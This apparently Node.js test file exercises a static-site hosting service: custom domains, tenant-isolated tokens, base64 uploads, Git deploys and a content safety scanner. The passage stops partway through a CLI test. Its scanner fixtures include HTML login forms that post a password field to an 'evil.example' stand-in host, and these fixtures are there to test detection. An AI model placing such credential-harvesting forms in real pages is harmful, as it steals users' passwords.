import assert from 'node:assert/strict';
import fsp from 'node:fs/promises';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';

import { createPagesClient } from '../sdk/fd-pages-client.js';
import { startTestServer, uploadZip, makeZip, TEST_TOKEN } from './helpers.js';

function rawRequest(baseUrl, pathname, { method = 'GET', headers = {}, body } = {}) {
  const u = new URL(baseUrl);
  return new Promise((resolve, reject) => {
    const req = http.request({
      hostname: u.hostname,
      port: u.port,
      path: pathname,
      method,
      headers,
    }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => resolve({
        status: res.statusCode,
        headers: res.headers,
        body: Buffer.concat(chunks).toString('utf8'),
      }));
    });
    req.on('error', reject);
    if (body !== undefined) req.write(body);
    req.end();
  });
}

async function api(baseUrl, pathname, { method = 'GET', token = TEST_TOKEN, body, headers = {}, raw = false } = {}) {
  const finalHeaders = { ...headers };
  if (token) finalHeaders.Authorization = `Bearer ${token}`;
  let payload = body;
  if (body !== undefined && typeof body === 'object' && !Buffer.isBuffer(body) && !(body instanceof Uint8Array)) {
    finalHeaders['Content-Type'] = finalHeaders['Content-Type'] || 'application/json';
    payload = JSON.stringify(body);
  }
  const res = await fetch(`${baseUrl}${pathname}`, { method, headers: finalHeaders, body: payload });
  const text = await res.text();
  if (raw) return { status: res.status, headers: res.headers, text, json: null };
  let json = null;
  try { json = text ? JSON.parse(text) : null; } catch { json = null; }
  return { status: res.status, headers: res.headers, text, json };
}

function uploadBase64(baseUrl, payload, contentType, pathname, { token = TEST_TOKEN } = {}) {
  const encoded = Buffer.isBuffer(payload) ? payload.toString('base64') : Buffer.from(String(payload), 'utf8').toString('base64');
  return api(baseUrl, pathname, {
    method: 'POST',
    token,
    raw: true,
    headers: {
      'Content-Type': 'text/plain; charset=utf-8',
      'X-FD-Pages-Encoding': 'base64',
      'X-FD-Pages-Content-Type': contentType,
    },
    body: encoded,
  });
}

test('v0.16 custom domains: add, verify via DNS TXT, host routing, robots/noindex, limits and delete', async (t) => {
  const txtRecords = new Map();
  const dnsResolver = {
    async resolveTxt(name) {
      return txtRecords.get(name) || [];
    },
  };
  const { baseUrl, config } = await startTestServer(t, { maxDomainsPerSite: 1 }, { dnsResolver });

  const meta = await api(baseUrl, '/v1/meta');
  assert.equal(meta.status, 200);
  assert.equal(meta.json.version, '0.20.0');
  for (const cap of ['sites.custom_domains', 'sites.domain_verify', 'sites.allow_index', 'content.safety_scan', 'sites.rescan']) {
    assert.ok(meta.json.capabilities.includes(cap), `missing capability ${cap}`);
  }
  assert.equal(meta.json.webhookEvents.includes('site.domain.created'), true);
  assert.equal(meta.json.webhookEvents.includes('site.domain.verified'), true);
  assert.equal(meta.json.webhookEvents.includes('site.domain.deleted'), true);
  assert.equal(meta.json.limits.maxDomainsPerSite, 1);
  assert.equal(meta.json.limits.scanMaxFiles, 500);
  assert.equal(meta.json.limits.scanMaxFileBytes, 1048576);
  assert.equal(meta.json.limits.gitFetchTimeoutMs, 30000);

  const up = await api(baseUrl, '/v1/sites?name=shop&allow_index=1', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: '<!doctype html><html><body><h1>Shop Home</h1><a href="/about.html">About</a></body></html>',
  });
  assert.equal(up.status, 201);
  const site = up.json.site;
  assert.equal(site.allowIndex, true);
  assert.equal(site.scanStatus, 'clean');

  const site2Res = await api(baseUrl, '/v1/sites?name=other', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: '<!doctype html><h1>Other</h1>',
  });
  assert.equal(site2Res.status, 201);
  const site2 = site2Res.json.site;
  assert.equal(site2.allowIndex, false);

  // invalid / reserved hostnames
  let res = await api(baseUrl, `/v1/sites/${site.id}/domains`, { method: 'POST', body: { hostname: 'https://bad.example/path' } });
  assert.equal(res.status, 400);
  assert.equal(res.json.error.code, 'invalid_hostname');
  res = await api(baseUrl, `/v1/sites/${site.id}/domains`, { method: 'POST', body: { hostname: 'shop.finddatatech.cloud' } });
  assert.equal(res.status, 400);
  assert.equal(res.json.error.code, 'reserved_hostname');

  // add and inspect verification instructions
  res = await api(baseUrl, `/v1/sites/${site.id}/domains`, { method: 'POST', body: { hostname: 'Shop.Example.Test' } });
  assert.equal(res.status, 201);
  const domain = res.json.domain;
  assert.equal(domain.hostname, 'shop.example.test');
  assert.equal(domain.status, 'pending');
  assert.equal(domain.verification.txtName, '_fd-pages-verify.shop.example.test');
  assert.match(domain.verification.txtValue, /^fd-pages-verify=[0-9a-f]+$/);
  const verifyToken = domain.verification.txtValue.split('=')[1];
  assert.equal(domain.verification.cnameTarget, 'pages.finddatatech.cloud');
  assert.equal(domain.url, null);
  assert.equal(domain.tls.status, 'pending_domain_verification');

  // duplicate hostname on another site
  res = await api(baseUrl, `/v1/sites/${site2.id}/domains`, { method: 'POST', body: { hostname: 'shop.example.test' } });
  assert.equal(res.status, 409);
  assert.equal(res.json.error.code, 'domain_taken');

  // per-site limit
  res = await api(baseUrl, `/v1/sites/${site.id}/domains`, { method: 'POST', body: { hostname: 'second.example.test' } });
  assert.equal(res.status, 429);
  assert.equal(res.json.error.code, 'domain_limit');

  // verify fails without TXT, succeeds with exact TXT
  res = await api(baseUrl, `/v1/sites/${site.id}/domains/${domain.id}/verify`, { method: 'POST', body: {} });
  assert.equal(res.status, 409);
  assert.equal(res.json.error.code, 'domain_not_verified');
  txtRecords.set(domain.verification.txtName, [['wrong=value']]);
  res = await api(baseUrl, `/v1/sites/${site.id}/domains/${domain.id}/verify`, { method: 'POST', body: {} });
  assert.equal(res.status, 409);
  txtRecords.set(domain.verification.txtName, [[`fd-pages-verify=${verifyToken}`]]);
  res = await api(baseUrl, `/v1/sites/${site.id}/domains/${domain.id}/verify`, { method: 'POST', body: {} });
  assert.equal(res.status, 200);
  assert.equal(res.json.verified, true);
  assert.equal(res.json.domain.status, 'active');
  assert.equal(res.json.domain.url, 'https://shop.example.test/');
  assert.equal(res.json.domain.tls.status, 'edge_activation_required');
  // idempotent verify on active domain
  res = await api(baseUrl, `/v1/sites/${site.id}/domains/${domain.id}/verify`, { method: 'POST', body: {} });
  assert.equal(res.status, 200);
  assert.equal(res.json.domain.status, 'active');

  // list endpoints
  res = await api(baseUrl, `/v1/sites/${site.id}/domains`);
  assert.equal(res.status, 200);
  assert.equal(res.json.domains.length, 1);
  res = await api(baseUrl, '/v1/domains');
  assert.equal(res.status, 200);
  assert.equal(res.json.total, 1);
  res = await api(baseUrl, `/v1/sites/${site.id}`);
  assert.equal(res.status, 200);
  assert.equal(res.json.domains[0].hostname, 'shop.example.test');

  // host routing: active custom domain serves root-relative content and absolute report badge
  let rr = await rawRequest(baseUrl, '/', { headers: { Host: 'shop.example.test' } });
  assert.equal(rr.status, 200);
  assert.match(rr.body, /Shop Home/);
  assert.ok(rr.body.includes('/report?token='));
  assert.ok(rr.body.includes(`site%3A${site.id}`));
  assert.equal(rr.headers['x-robots-tag'], undefined);
  rr = await rawRequest(baseUrl, '/', { headers: { Host: 'SHOP.EXAMPLE.TEST:443' } });
  assert.equal(rr.status, 200);
  assert.match(rr.body, /Shop Home/);

  // robots allow by default when allowIndex=true, and no x-robots-tag
  rr = await rawRequest(baseUrl, '/robots.txt', { headers: { Host: 'shop.example.test' } });
  assert.equal(rr.status, 200);
  assert.match(rr.body, /Allow: \//);
  assert.equal(rr.headers['x-robots-tag'], undefined);

  // POST on custom domain is rejected
  rr = await rawRequest(baseUrl, '/', { method: 'POST', headers: { Host: 'shop.example.test', 'Content-Length': '0' } });
  assert.equal(rr.status, 405);

  // root-relative redirects are preserved (no /p/<ident> prefix)
  res = await api(baseUrl, `/v1/sites/${site.id}`, {
    method: 'PATCH',
    body: { redirects: [{ from: '/old', to: '/about.html', status: 301 }] },
  });
  assert.equal(res.status, 200);
  rr = await rawRequest(baseUrl, '/old', { headers: { Host: 'shop.example.test' } });
  assert.equal(rr.status, 301);
  assert.equal(rr.headers.location, '/about.html');

  // disable indexing: robots disallow and HTML gets X-Robots-Tag noindex
  res = await api(baseUrl, `/v1/sites/${site.id}`, { method: 'PATCH', body: { allow_index: false } });
  assert.equal(res.status, 200);
  assert.equal(res.json.site.allowIndex, false);
  rr = await rawRequest(baseUrl, '/robots.txt', { headers: { Host: 'shop.example.test' } });
  assert.match(rr.body, /Disallow: \//);
  rr = await rawRequest(baseUrl, '/', { headers: { Host: 'shop.example.test' } });
  assert.match(String(rr.headers['x-robots-tag'] || ''), /noindex/);
  res = await api(baseUrl, `/v1/sites/${site.id}`, { method: 'PATCH', body: { allow_index: 'not-bool' } });
  assert.equal(res.status, 400);

  // suspended site returns 410; resuming restores content
  res = await api(baseUrl, `/v1/sites/${site.id}`, { method: 'PATCH', body: { suspended: true, suspend_reason: 'test hold' } });
  assert.equal(res.status, 200);
  rr = await rawRequest(baseUrl, '/', { headers: { Host: 'shop.example.test' } });
  assert.equal(rr.status, 410);
  res = await api(baseUrl, `/v1/sites/${site.id}`, { method: 'PATCH', body: { suspended: false } });
  assert.equal(res.status, 200);

  // delete domain: host no longer routes to custom site content; unknown Host is
  // answered with an edge-marked 404 instead of falling through to the platform homepage.
  res = await api(baseUrl, `/v1/sites/${site.id}/domains/${domain.id}`, { method: 'DELETE' });
  assert.equal(res.status, 200);
  assert.equal(res.json.ok, true);
  rr = await rawRequest(baseUrl, '/', { headers: { Host: 'shop.example.test' } });
  assert.equal(rr.status, 404);
  assert.equal(rr.headers['x-fd-pages-edge'], 'custom-domain');
  assert.equal(rr.headers['cache-control'], 'no-store');
  assert.ok(!rr.body.includes('Shop Home'));

  // SDK domain + whoami helpers work end-to-end
  const client = createPagesClient({ baseUrl, token: TEST_TOKEN });
  const who = await client.whoami();
  assert.equal(who.auth.root, true);
  const added = await client.addDomain(site2.id, 'sdk.example.test');
  assert.equal(added.domain.hostname, 'sdk.example.test');
  assert.equal((await client.listDomains(site2.id)).domains.length, 1);
  assert.equal((await client.listAllDomains()).total, 1);
  await client.deleteDomain(site2.id, added.domain.id);
  assert.equal((await client.listDomains(site2.id)).domains.length, 0);

  assert.equal(config.maxDomainsPerSite, 1);
});

test('v0.16 content safety scan: block uploads/preflight, block versions, audit, warn mode and rescan', async (t) => {
  const badHtml = '<!doctype html><html><body><form action="https://evil.example/collect" method="post"><input type="password" name="pw"><button>Login</button></form></body></html>';
  const { baseUrl, dir } = await startTestServer(t);

  let res = await api(baseUrl, '/v1/sites?name=bad', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: badHtml,
  });
  assert.equal(res.status, 422);
  assert.equal(res.json.error.code, 'content_blocked');
  assert.equal((await api(baseUrl, '/v1/sites')).json.sites.length, 0);

  res = await api(baseUrl, '/v1/audit?action=site.scan_blocked');
  assert.equal(res.status, 200);
  assert.equal(res.json.events.length, 1);
  assert.equal(res.json.events[0].action, 'site.scan_blocked');

  // preflight exposes securityScan, strict fails, non-strict remains ok
  res = await api(baseUrl, '/v1/sites/preflight?strict=1', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: badHtml,
  });
  assert.equal(res.status, 200);
  assert.equal(res.json.ok, false);
  assert.equal(res.json.securityScan.status, 'flagged');
  assert.ok(res.json.errors.some((e) => e.code === 'content_blocked'));
  res = await api(baseUrl, '/v1/sites/preflight', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: badHtml,
  });
  assert.equal(res.status, 200);
  assert.equal(res.json.ok, true);
  assert.equal(res.json.securityScan.status, 'flagged');

  // blocked executable in zip
  const z = makeZip({ 'index.html': '<h1>ok</h1>', 'tool.exe': 'MZ' });
  res = await api(baseUrl, '/v1/sites?name=exe', {
    method: 'POST',
    headers: { 'Content-Type': 'application/zip' },
    body: z,
  });
  assert.equal(res.status, 422);
  assert.equal(res.json.error.code, 'content_blocked');

  // clean upload works; clean version upload works; unsafe version upload rejected atomically
  const up = await uploadZip(baseUrl, { 'index.html': '<!doctype html><h1>Clean v1</h1>' }, { name: 'clean' });
  assert.equal(up.status, 201);
  const upBody = await up.json();
  assert.equal(upBody.site.scanStatus, 'clean');
  const initialVersions = await api(baseUrl, `/v1/sites/${upBody.site.id}`);
  assert.equal(initialVersions.json.versions[0].scanStatus, 'clean');
  const siteId = upBody.site.id;

  res = await api(baseUrl, `/v1/sites/${siteId}/versions`, {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: badHtml,
  });
  assert.equal(res.status, 422);
  assert.equal(res.json.error.code, 'content_blocked');
  const detail = await api(baseUrl, `/v1/sites/${siteId}`);
  assert.equal(detail.json.site.currentVersion, 1);
  assert.equal(detail.json.versions.length, 1);

  res = await api(baseUrl, `/v1/sites/${siteId}/versions`, {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: '<!doctype html><h1>Clean v2</h1>',
  });
  assert.equal(res.status, 201);
  assert.equal(res.json.version.version, 2);
  assert.equal((await api(baseUrl, `/v1/sites/${siteId}`)).json.site.currentVersion, 2);

  // warn mode accepts flagged upload, then manual rescan after fixing files returns clean
  const warnServer = await startTestServer(t, { scanMode: 'warn' });
  res = await api(warnServer.baseUrl, '/v1/sites?name=warned', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: badHtml,
  });
  assert.equal(res.status, 201);
  const warnSite = res.json.site;
  assert.equal(warnSite.scanStatus, 'flagged');
  assert.ok(warnSite.scanFindings.length >= 1);
  const warnDetail = await api(warnServer.baseUrl, `/v1/sites/${warnSite.id}`);
  assert.equal(warnDetail.json.versions[0].scanStatus, 'flagged');

  const v1Dir = path.join(warnServer.dir, 'sites', warnSite.id, 'versions', 'v1');
  await fsp.writeFile(path.join(v1Dir, 'index.html'), '<!doctype html><h1>Fixed</h1>');
  res = await api(warnServer.baseUrl, `/v1/sites/${warnSite.id}/scan`, { method: 'POST', body: {} });
  assert.equal(res.status, 200);
  assert.equal(res.json.scan.status, 'clean');
  const detailWarn = await api(warnServer.baseUrl, `/v1/sites/${warnSite.id}`);
  assert.equal(detailWarn.json.site.scanStatus, 'clean');
  assert.deepEqual(detailWarn.json.site.scanFindings, []);

  // clean-site rescan via SDK
  const client = createPagesClient({ baseUrl, token: TEST_TOKEN });
  const scanRes = await client.scanSite(siteId);
  assert.equal(scanRes.scan.status, 'clean');

  // missing site files yields 409
  await fsp.rm(path.join(dir, 'sites', siteId, 'versions', 'v2'), { recursive: true, force: true });
  res = await api(baseUrl, `/v1/sites/${siteId}/scan`, { method: 'POST', body: {} });
  assert.equal(res.status, 409);
  assert.equal(res.json.error.code, 'site_files_missing');
});

test('v0.16 owner-scoped API tokens enforce tenant isolation and base64 uploads bypass raw-body WAF blocks', async (t) => {
  const { baseUrl } = await startTestServer(t);

  const alphaUp = await api(baseUrl, '/v1/sites?name=alpha-site&owner=alpha', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: '<!doctype html><h1>Alpha</h1>',
  });
  assert.equal(alphaUp.status, 201);
  const alphaSite = alphaUp.json.site;
  const betaUp = await api(baseUrl, '/v1/sites?name=beta-site&owner=beta', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: '<!doctype html><h1>Beta</h1>',
  });
  assert.equal(betaUp.status, 201);
  const betaSite = betaUp.json.site;

  // root shares for both
  await api(baseUrl, `/v1/sites/${alphaSite.id}/shares`, { method: 'POST', body: { ttl_hours: 24 } });
  await api(baseUrl, `/v1/sites/${betaSite.id}/shares`, { method: 'POST', body: { ttl_hours: 24 } });

  let res = await api(baseUrl, '/v1/tokens', {
    method: 'POST',
    body: { name: 'alpha-ci', scopes: 'sites:read,sites:write,shares:read,shares:write,analytics:read,admin', owner: 'alpha' },
  });
  assert.equal(res.status, 201);
  assert.equal(res.json.token.owner, 'alpha');
  const alphaToken = res.json.token.token;

  const withAlpha = (pathname, opts = {}) => api(baseUrl, pathname, { ...opts, token: alphaToken });

  res = await withAlpha('/v1/auth/whoami');
  assert.equal(res.status, 200);
  assert.equal(res.json.auth.root, false);
  assert.equal(res.json.auth.owner, 'alpha');
  assert.ok(res.json.auth.scopes.includes('sites:write') || res.json.auth.scopes.includes('admin'));

  // list only sees alpha sites/shares
  res = await withAlpha('/v1/sites');
  assert.equal(res.status, 200);
  assert.deepEqual(res.json.sites.map((s) => s.id), [alphaSite.id]);
  res = await withAlpha('/v1/shares');
  assert.equal(res.status, 200);
  assert.ok(res.json.shares.length >= 1);
  assert.ok(res.json.shares.every((sh) => sh.siteId === alphaSite.id));

  // cannot request another owner or access beta resources
  res = await withAlpha('/v1/sites?owner=beta');
  assert.equal(res.status, 403);
  assert.equal(res.json.error.code, 'forbidden_owner');
  res = await withAlpha(`/v1/sites/${betaSite.id}`);
  assert.equal(res.status, 404);
  res = await withAlpha(`/v1/sites/${betaSite.id}`, { method: 'PATCH', body: { name: 'hijack' } });
  assert.equal(res.status, 404);
  res = await withAlpha(`/v1/sites/${betaSite.id}/shares`, { method: 'POST', body: { ttl_hours: 1 } });
  assert.equal(res.status, 404);
  res = await withAlpha('/v1/sites?name=x&owner=beta', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: '<h1>x</h1>',
  });
  assert.equal(res.status, 403);
  assert.equal(res.json.error.code, 'forbidden_owner');
  res = await withAlpha(`/v1/sites/${alphaSite.id}`, { method: 'PATCH', body: { owner: 'beta' } });
  assert.equal(res.status, 403);
  assert.equal(res.json.error.code, 'forbidden_owner');

  // global endpoints are forbidden
  for (const p of ['/v1/stats', '/v1/tokens', '/v1/audit', '/v1/webhooks', '/v1/domains']) {
    res = await withAlpha(p);
    assert.equal(res.status, 403, `expected 403 for ${p}`);
    assert.equal(res.json.error.code, 'forbidden_owner_scope');
  }

  // creating without owner inherits alpha
  res = await withAlpha('/v1/sites?name=inherited', {
    method: 'POST',
    headers: { 'Content-Type': 'text/html' },
    body: '<!doctype html><h1>Inherited</h1>',
  });
  assert.equal(res.status, 201);
  assert.equal(res.json.site.owner, 'alpha');
  const inheritedSite = res.json.site;

  // share creation works for owned site
  res = await withAlpha(`/v1/sites/${inheritedSite.id}/shares`, { method: 'POST', body: { ttl_hours: 24 } });
  assert.equal(res.status, 201);
  assert.equal(res.json.share.siteId, inheritedSite.id);

  // analytics requires owned site_id
  res = await withAlpha('/v1/analytics/overview?days=7');
  assert.equal(res.status, 403);
  assert.equal(res.json.error.code, 'owner_scope_required');
  res = await withAlpha(`/v1/analytics/overview?days=7&site_id=${betaSite.id}`);
  assert.equal(res.status, 404);
  res = await withAlpha(`/v1/analytics/overview?days=7&site_id=${alphaSite.id}`);
  assert.equal(res.status, 200);

  // domains inherit owner boundary
  res = await withAlpha(`/v1/sites/${betaSite.id}/domains`);
  assert.equal(res.status, 404);
  res = await withAlpha(`/v1/sites/${alphaSite.id}/domains`, { method: 'POST', body: { hostname: 'alpha.example.test' } });
  assert.equal(res.status, 201);

  // base64 upload ZIP and HTML (WAF-safe text/plain transport)
  const zip64 = uploadBase64(baseUrl, makeZip({
    'index.html': '<!doctype html><h1>From Base64 Zip</h1>',
    'assets/app.js': 'console.log(1);',
  }), 'application/zip', '/v1/sites?name=b64zip');
  const zipRes = await zip64;
  assert.equal(zipRes.status, 201, zipRes.text);
  const zipJson = JSON.parse(zipRes.text);
  assert.equal(zipJson.site.fileCount, 2);
  assert.equal(zipJson.site.scanStatus, 'clean');
  const shareRes = await api(baseUrl, `/v1/sites/${zipJson.site.id}/shares`, { method: 'POST', body: { ttl_hours: 24 } });
  assert.equal(shareRes.status, 201);
  const pub = await fetch(shareRes.json.share.url.replace('https://pages.finddatatech.cloud', baseUrl));
  assert.equal(pub.status, 200);
  assert.match(await pub.text(), /From Base64 Zip/);

  const html64 = await uploadBase64(baseUrl, '<!doctype html><h1>B64 HTML</h1>', 'text/html', '/v1/sites?name=b64html&allow_index=1');
  assert.equal(html64.status, 201, html64.text);
  const htmlJson = JSON.parse(html64.text);
  assert.equal(htmlJson.site.allowIndex, true);
  assert.equal(htmlJson.site.scanStatus, 'clean');

  // base64 errors
  res = await api(baseUrl, '/v1/sites?name=bad64', {
    method: 'POST',
    headers: { 'Content-Type': 'text/plain; charset=utf-8', 'X-FD-Pages-Encoding': 'base64', 'X-FD-Pages-Content-Type': 'application/zip' },
    body: '!!!not-base64!!!',
  });
  assert.equal(res.status, 400);
  assert.equal(res.json.error.code, 'invalid_base64');
  res = await api(baseUrl, '/v1/sites?name=missingtype', {
    method: 'POST',
    headers: { 'Content-Type': 'text/plain; charset=utf-8', 'X-FD-Pages-Encoding': 'base64' },
    body: Buffer.from('<h1>x</h1>').toString('base64'),
  });
  assert.equal(res.status, 400);
  assert.equal(res.json.error.code, 'invalid_upload');

  // base64 size cap (decoded limit)
  const smallServer = await startTestServer(t, { base64UploadMaxBytes: 80 });
  res = await uploadBase64(smallServer.baseUrl, makeZip({ 'index.html': '<h1>too large for 80 bytes</h1>'.repeat(4) }), 'application/zip', '/v1/sites?name=big');
  assert.equal(res.status, 413);
  assert.equal(JSON.parse(res.text).error.code, 'too_large');

  // SDK base64 + owner helpers
  const rootClient = createPagesClient({ baseUrl, token: TEST_TOKEN });
  const created = await rootClient.createApiToken({ name: 'sdk-owner', scopes: 'sites:read', owner: 'beta' });
  assert.equal(created.token.owner, 'beta');
  const sdkOwner = createPagesClient({ baseUrl, token: created.token.token });
  const betaList = await sdkOwner.listSites();
  assert.deepEqual(betaList.sites.map((s) => s.id), [betaSite.id]);
  const sdkBase64 = await rootClient.uploadHtmlSite('<h1>SDK base64</h1>', { name: 'sdkb64', base64: true });
  assert.equal(sdkBase64.site.name, 'sdkb64');
});

test('v0.16 Git repository deploy: GitHub/Gitee archive fetch, subdir, validation, scan and audit', async (t) => {
  const fetched = [];
  const fetchImpl = async (url) => {
    fetched.push(String(url));
    if (String(url).includes('acme/fail')) return new Response('nope', { status: 500 });
    if (String(url).includes('acme/unsafe')) {
      return new Response(makeZip({ 'repo-main/index.html': '<form action="https://evil.example/x"><input type="password" name="p"></form>' }), { status: 200 });
    }
    return new Response(makeZip({
      'repo-main/index.html': '<!doctype html><h1>Git Root</h1>',
      'repo-main/dist/index.html': '<!doctype html><h1>Git Dist</h1><a href="/app.js">app</a>',
      'repo-main/dist/app.js': 'console.log("dist");',
      'repo-main/README.md': '# repo',
    }), { status: 200 });
  };
  const { baseUrl } = await startTestServer(t, {}, { fetchImpl });

  const up = await uploadZip(baseUrl, { 'index.html': '<h1>Initial</h1>' }, { name: 'git-site' });
  assert.equal(up.status, 201);
  const site = (await up.json()).site;
  let res = await api(baseUrl, `/v1/sites/${site.id}/deploy-tokens`, { method: 'POST', body: { label: 'ci-git' } });
  assert.equal(res.status, 201);
  const deployToken = res.json.deployToken.token;

  const pagesClient = createPagesClient({ baseUrl, token: 'unused' });
  res = await api(baseUrl, `/deploy/${deployToken}/git`, {
    method: 'POST',
    token: null,
    body: { provider: 'github', repo: 'acme/site', ref: 'release/v1', subdir: 'dist', note: 'from github', spa: true },
  });
  assert.equal(res.status, 201, res.text);
  assert.equal(res.json.ok, true);
  assert.equal(res.json.site.currentVersion, 2);
  assert.equal(res.json.site.spa, true);
  assert.equal(res.json.version.version, 2);
  assert.equal(res.json.activated, true);
  assert.equal(res.json.source.provider, 'github');
  assert.equal(res.json.source.repo, 'acme/site');
  assert.equal(res.json.source.ref, 'release/v1');
  assert.equal(res.json.source.subdir, 'dist');
  assert.equal(res.json.source.archiveUrl, 'https://github.com/acme/site/archive/release/v1.zip');
  assert.ok(fetched.includes('https://github.com/acme/site/archive/release/v1.zip'));

  // site content comes from the selected subdir and is served with SPA fallback
  const share = await api(baseUrl, `/v1/sites/${site.id}/shares`, { method: 'POST', body: { ttl_hours: 24 } });
  const shareTokenUrl = share.json.share.url.replace('https://pages.finddatatech.cloud', baseUrl);
  let page = await fetch(shareTokenUrl);
  assert.equal(page.status, 200);
  assert.match(await page.text(), /Git Dist/);
  page = await fetch(shareTokenUrl.replace(/\/$/, '') + '/app.js');
  assert.equal(page.status, 200);
  assert.match(await page.text(), /dist/);

  // draft deploy via SDK deployGit (gitee archive URL, default ref main)
  const draft = await pagesClient.deployGit(deployToken, { provider: 'gitee', repo: 'acme/site', activate: false, note: 'draft from gitee' });
  assert.equal(draft.site.currentVersion, 2);
  assert.equal(draft.version.version, 3);
  assert.equal(draft.activated, false);
  assert.equal(draft.source.archiveUrl, 'https://gitee.com/acme/site/repository/archive/main.zip');
  assert.ok(fetched.includes('https://gitee.com/acme/site/repository/archive/main.zip'));

  // validation errors
  const cases = [
    [{ provider: 'gitlab', repo: 'acme/site' }, 'invalid_provider'],
    [{ provider: 'github', repo: '../bad' }, 'invalid_repo'],
    [{ provider: 'github', repo: 'acme/site', ref: '../main' }, 'invalid_ref'],
    [{ provider: 'github', repo: 'acme/site', subdir: '../dist' }, 'invalid_subdir'],
    [{ provider: 'github', repo: 'acme/site', subdir: 'missing-dir' }, 'subdir_not_found'],
  ];
  for (const [body, code] of cases) {
    res = await api(baseUrl, `/deploy/${deployToken}/git`, { method: 'POST', token: null, body });
    assert.equal(res.status, 400, `${code}: ${res.text}`);
    assert.equal(res.json.error.code, code);
  }
  res = await api(baseUrl, `/deploy/${deployToken}/git`, { method: 'POST', token: null, body: { provider: 'github', repo: 'acme/fail' } });
  assert.equal(res.status, 502);
  assert.equal(res.json.error.code, 'git_fetch_failed');
  res = await api(baseUrl, `/deploy/${deployToken}/git`, { method: 'POST', token: null, body: { provider: 'github', repo: 'acme/unsafe' } });
  assert.equal(res.status, 422);
  assert.equal(res.json.error.code, 'content_blocked');

  // invalid deploy token
  res = await api(baseUrl, '/deploy/not-a-real-token/git', { method: 'POST', token: null, body: { provider: 'github', repo: 'acme/site' } });
  assert.equal(res.status, 401);

  // audit trail records provider/repo/ref/subdir and via=git
  res = await api(baseUrl, '/v1/audit?action=deploy_token.use&limit=10');
  assert.equal(res.status, 200);
  const gitEvent = res.json.events.find((e) => e.detail && e.detail.via === 'git' && e.detail.provider === 'github');
  assert.ok(gitEvent, 'missing git deploy audit event');
  assert.equal(gitEvent.detail.repo, 'acme/site');
  assert.equal(gitEvent.detail.ref, 'release/v1');
  assert.equal(gitEvent.detail.subdir, 'dist');
});

test('v0.16 admin console, config defaults and SDK exports include v0.16 surfaces', async (t) => {
  const { adminConsoleHtml } = await import('../src/admin-console.js');
  const { loadConfig } = await import('../src/config.js');
  const html = adminConsoleHtml({ version: '0.20.0', publicBaseUrl: 'https://pages.finddatatech.cloud' });
  for (const text of [
    '0.20.0',
    'upload-allow-index',
    '允许搜索引擎收录',
    'token-owner',
    '限定 owner',
    'site-toggle-index',
    'site-rescan',
    'domain-add',
    'domain-verify',
    'domain-delete',
    '自定义域名',
    'edge_activation_required',
    'pending_domain_verification',
    'X-FD-Pages-Encoding',
    'base64',
    '内容安全扫描',
  ]) {
    assert.ok(html.includes(text), `admin html missing ${text}`);
  }
  const cfg = loadConfig({ DATABASE_URL: 'postgres://unused', PAGES_API_TOKEN: TEST_TOKEN });
  assert.equal(cfg.version, '0.20.0');
  assert.equal(cfg.maxDomainsPerSite, 10);
  assert.equal(cfg.scanMode, 'block');
  assert.equal(cfg.base64UploadMaxBytes, 25 * 1024 * 1024);
  assert.equal(cfg.customDomainCnameTarget, 'pages.finddatatech.cloud');
  const envCfg = loadConfig({
    DATABASE_URL: 'postgres://unused',
    PAGES_API_TOKEN: TEST_TOKEN,
    PAGES_SCAN_MODE: 'warn',
    PAGES_MAX_DOMAINS_PER_SITE: '3',
    PAGES_BASE64_UPLOAD_MAX_BYTES: '1024',
    PAGES_CUSTOM_DOMAIN_CNAME_TARGET: 'edge.example.com',
  });
  assert.equal(envCfg.scanMode, 'warn');
  assert.equal(envCfg.maxDomainsPerSite, 3);
  assert.equal(envCfg.base64UploadMaxBytes, 1024);
  assert.equal(envCfg.customDomainCnameTarget, 'edge.example.com');
  // default admin console version marker uses config version
  const server = await startTestServer(t);
  const page = await fetch(`${server.baseUrl}/admin`);
  assert.equal(page.status, 200);
  const text = await page.text();
  assert.ok(text.includes('v0.20.0'));
  assert.ok(text.includes('允许搜索引擎收录'));
  assert.ok(text.includes('自定义域名'));
  assert.ok(text.includes('限定 owner'));
});

const execFileAsync = promisify(execFile);
const binPath = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', 'bin', 'fd-pages.js');

async function runCliV16(args, env, cwd) {
  try {
    const { stdout, stderr } = await execFileAsync(process.execPath, [binPath, ...args], {
      cwd,
      env: { ...process.env, ...env },
      encoding: 'utf8',
    });
    return { status: 0, stdout, stderr };
  } catch (err) {
    return { status: typeof err.code === 'number' ? err.code : 1, stdout: err.stdout || '', stderr: err.stderr || '' };
  }
}

test('v0.16 CLI: whoami, base64 upload with allow-index, scan, custom domain lifecycle', async (t) => {
  let expectedToken = null;
  const dnsResolver = {
    async resolveTxt(name) {
      assert.equal(name, '_fd-pages-verify.shop.example.com');
      return [[`fd-pages-verify=${expectedToken}`]];
    },
  };
  const { baseUrl } = await startTestServer(t, {}, { dnsResolver });
  const tmp = await fsp.mkdtemp(path.join(os.tmpdir(), 'fd-pages-v16-cli-'));
  t.after(async () => { await fsp.rm(tmp, { recursive: true, force: true }); });
  const env = { FD_PAGES_URL: baseUrl, FD_PAGES_PUBLIC_URL: baseUrl, PAGES_API_TOKEN: TEST_TOKEN };

  let r = await runCliV16(['whoami', '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr);
  const who = JSON.parse(r.stdout);
  assert.equal(who.auth.root, true);

  const htmlPath = path.join(tmp, 'index.html');
  await fsp.writeFile(htmlPath, '<html><body><h1>v16 cli base64</h1></body></html>', 'utf8');
